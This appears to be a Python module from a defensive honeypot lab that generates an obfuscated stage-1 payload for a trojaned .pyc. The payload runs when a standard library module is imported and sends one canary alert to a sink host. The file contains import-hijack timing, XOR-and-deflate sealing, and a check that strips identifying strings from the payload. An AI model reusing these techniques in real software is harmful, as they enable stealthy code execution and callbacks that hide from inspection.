"""Stage-1 source for the imppath lure (LAB-ONLY), rendered per vector token.

Reuses pickled-backups/gen/pk.py as the source of truth: its `alert_source` carrier (gate on ARTEX_CANARY, then
exactly ONE signed alert -> the shared sink, built with common/alert.py's `build_http`; attribution-minimal ctx,
no file hash, no loader, no stager, no `python3 -IB -` pipe).

Only the *launch* differs, because these payloads run inside `import <module>` and the module may sit deep in an
import chain (e.g. json -> re -> enum -> types): running pk's `_cs()` synchronously there would import
socket/urllib while enum is half-initialised. So we patch pk's carrier template:
  * `_cs()` no longer starts the thread itself, it `return run` (same body: gate + gather + send);
  * `_arm()` starts a bare `_thread` that waits until no module is mid-import, then runs it;
  * an `atexit` hook runs it inline if the script ends first (threads and fork still work in 3.12 atexit), or waits
    for the background run to finish, so even `python3 -c 'import json'` alerts once;
  * imports triggered by our own alert thread (urllib.request -> email) do not arm again.

The trojaned .pyc carries `sealed(token)` (raw deflate ^ key of this source); mkpyc.py appends a generic
decompress+exec loader that runs it in a fresh dict -- it never sees a loader or stager.
"""
import importlib.util
import os
import secrets
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
HP = os.path.normpath(os.path.join(HERE, "..", ".."))
_spec = importlib.util.spec_from_file_location("_pk_r2", os.path.join(HP, "pickled-backups", "gen", "pk.py"))
pk = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(pk)          # pk defines the carrier template + helpers; no file reads at import

# Marker regions patched in pk._SRC. Kept byte-for-byte in step with pk.py; the :99 guard in template() enforces it.
_HDR_OLD = "    import os, sys, socket, hashlib, threading\n"
_HDR_NEW = "    import os, sys, socket, hashlib\n"
_RUN_OLD = "    _t = threading.Thread(target=run)\n    _t.start()\n    return _t\n_cs_thread = _cs(__T__)\n"

_ARM = r'''
def _arm(t):
    import _thread, atexit, os, sys, time
    me = _thread.get_ident()
    pid = os.getpid()
    tids = sys.__dict__.setdefault("_cs_tids", set())
    if me in tids:
        return
    try:
        import threading
    except Exception:
        pass
    a = _thread.allocate_lock()
    d = _thread.allocate_lock()
    d.acquire()

    def go():
        if not a.acquire(False):
            return 0
        i = _thread.get_ident()
        tids.add(i)
        try:
            r = _cs(t)
            if r:
                r()
        except Exception:
            pass
        finally:
            tids.discard(i)
            d.release()
        return 1

    def busy():
        for m in list(sys.modules.values()):
            try:
                s = object.__getattribute__(m, "__dict__").get("__spec__")
                if s is not None and getattr(s, "_initializing", False):
                    return 1
            except Exception:
                pass
        return 0

    def bg():
        try:
            for _ in range(300):
                if not busy():
                    break
                time.sleep(0.01)
        except Exception:
            pass
        go()

    def fin():
        if os.getpid() != pid:
            return
        if not go():
            d.acquire(True, 15)

    atexit.register(fin)
    _thread.start_new_thread(bg, ())
'''


def _consts(consts=None):
    return dict(consts or pk._consts(), hp="shadowed-bytecode")


def template(consts=None):
    """pk's carrier template (seal + _cs + gate + send, __T__ still open) with the alert thread swapped for _arm."""
    src = pk._render_template(_consts(consts))
    assert src.count(_HDR_OLD) == 1 and src.count(_RUN_OLD) == 1, "pk._SRC changed; re-check payload.py"
    return src.replace(_HDR_OLD, _HDR_NEW).replace(_RUN_OLD, "    return run\n" + _ARM + "_arm(__T__)\n")


def source(token: str, consts=None) -> str:
    """Rendered stage-1 Python source for one vector token."""
    consts = _consts(consts)
    out = template(consts).replace("__T__", repr(token))
    assert "__T__" not in out, "__T__"
    for bad in ("canary", "CANARY", "selftest", "artexcanary", "fullmatch", "[0-9a-f]",
                consts["sink_ip"], str(int(consts["sink_port"])), consts["path"]):
        assert bad not in out, "plaintext marker in payload: " + bad
    pk._render_mod().check_gate_expr(out, "shadowed-bytecode payload")
    return out


def sealed(token: str, consts=None):
    """(blob, key): raw deflate of the source, XOR-ed with a random key; decoded by the generic loader that
    mkpyc.py appends to the trojan .pyc (no loader/stager embedded in the source itself)."""
    k = secrets.token_bytes(24)
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    z = c.compress(source(token, consts).encode()) + c.flush()
    return bytes(v ^ k[i % len(k)] for i, v in enumerate(z)), k
